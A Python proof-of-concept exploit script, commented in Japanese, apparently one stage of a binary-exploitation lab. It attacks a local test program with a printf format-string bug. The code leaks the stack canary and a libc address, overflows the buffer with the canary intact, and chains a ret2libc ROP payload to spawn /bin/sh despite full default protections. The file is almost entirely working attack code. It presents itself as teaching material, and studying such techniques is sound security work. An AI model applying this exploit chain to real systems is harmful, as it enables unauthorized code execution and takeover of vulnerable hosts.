"""exploit_fmt.py の段階。"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker
# -*- coding: utf-8 -*-
"""
hello_fmt (printf(buf) の書式文字列バグ) に対する PoC。

対象: cc -Wall -o hello_fmt hello_fmt.c
      → Full RELRO / Stack Canary / NX / PIE、加えて ASLR(=2) も有効
      （= デフォルト防御フル。何も外していない！）

素の hello は「リークの口が無い」ために、このデフォルト防御の下では RCE に届かなかった
(exploit_default.py 参照)。hello_fmt は printf(buf) という “真のリーク口” を 1 つ持つだけ。
それだけで全部の防御が連鎖的に剥がれる:

  1) 書式文字列 %N$p で「カナリア」と「libc 上の戻りアドレス」をリーク
     - ループ(while scanf)のおかげで EOF 無しに何度でもリークできる
     - カナリアは %39$、libc 戻りは %41$(libc base からの固定オフセット 0x2a601)
  2) リークしたカナリアを正しい位置に埋めたままバッファオーバーフローする
     → __stack_chk_fail を回避して saved RIP を奪える
     - printf(buf) は payload を解釈し得るが、カナリア LSB=0x00 でちょうど止まるため安全
  3) saved RIP に ret2libc(system("/bin/sh")) を置く
     - libc base が分かっているので system / "/bin/sh" / pop rdi を解決できる
  4) PTY のソフト EOF(Ctrl-D)でループを抜けて発火 → fd 0 は開いたままなので対話シェル

学習・検証目的のみ。自分が管理する環境でのみ使用すること。
"""




BIN = "hello_fmt"
OFF_CANARY = 264          # gdb: buf→canary
OFF_RIP = 280             # gdb: buf→saved RIP
# libc のベースはこの段階では /proc/<pid>/maps から取る（定数は使わない）
# canonical PTY 経由で送るので避けるバイト = scanf 空白 + VEOF(0x04)
BAD = b"\t\n\x0b\x0c\r \x04"






def attempt(libc):
    m, s = pty.openpty()
    set_tty(s)
    p = subprocess.Popen(argv(BIN), stdin=s, stdout=s, stderr=s, close_fds=True)

    # --- 1) 書式文字列でリーク（ループ中なので EOF 不要）---
    os.write(m, b"%39$p.%41$p\n")
    time.sleep(0.15)
    line = read_for(m).split(b"\n")[0]
    try:
        canary_s, libcret_s = line.split(b".")
        canary = int(canary_s, 16)
        libc_ret = int(libcret_s, 16)
    except Exception:
        p.kill(); os.close(m); os.close(s); return None, "leak parse"
    if canary & 0xFF != 0 or libc_ret >> 40 == 0x7FFF:    # canary は LSB=00, libc は非スタック
        p.kill(); os.close(m); os.close(s); return None, "leak sanity"

    libc.address = libc_base(p.pid)   # ゲストの libc は qemu プロセスの maps から取る
    if libc.address & 0xFFF:
        p.kill(); os.close(m); os.close(s); return None, "base unaligned"

    rop = ROP(libc)
    pop_rdi = rop.find_gadget(["pop rdi", "ret"])[0]
    ret = rop.find_gadget(["ret"])[0]
    system = libc.sym["system"]
    binsh = next(libc.search(b"/bin/sh\x00"))

    # --- 2) 正しいカナリアを埋めたままオーバーフロー → 3) ret2libc ---
    payload = flat(
        b"A" * OFF_CANARY,
        p64(canary),            # ← リークしたカナリアでそのまま埋める(検知回避)
        p64(libc.address),      # saved rbp (有効な可読アドレスにしておく)
        p64(pop_rdi), p64(binsh), p64(ret), p64(system),  # system("/bin/sh")
    )
    if any(b in BAD for b in payload):
        p.kill(); os.close(m); os.close(s); return None, "badchars(retry)"

    os.write(m, payload + b"\n")   # トークン投入(scanf=1, printf は canary LSB=00 で停止)
    time.sleep(0.15)
    os.write(m, b"\x04")           # Ctrl-D → ループ脱出 → main ret → ret2libc
    time.sleep(0.3)

    # --- 4) 対話シェルへコマンド送出(スペース可) ---
    os.write(m, f"id; hostname; echo {stage_marker(5)}\n".encode())
    time.sleep(0.4)
    out = read_for(m, 0.6)
    p.kill(); os.close(m); os.close(s)

    if stage_marker(5).encode() in out or b"uid=" in out:
        return (libc.address, canary, out), None
    return None, "no shell"


def main():
    elf = ELF(binary(BIN), checksec=False)
    libc = libc_elf()
    for i in range(20):
        res, err = attempt(libc)
        if res:
            base, canary, out = res
            log.success("leaked canary = %#x", canary)
            log.success("libc base     = %#x", base)
            log.success("デフォルト防御フル(Canary/NX/PIE/Full RELRO/ASLR)を破って得たシェル(try %d):\n%s",
                        i, out.decode(errors="replace").strip())
            return
        log.info("try %d: %s", i, err)
    log.error("失敗しました")


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # print だけで終わる段階は成功扱い
        return True
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
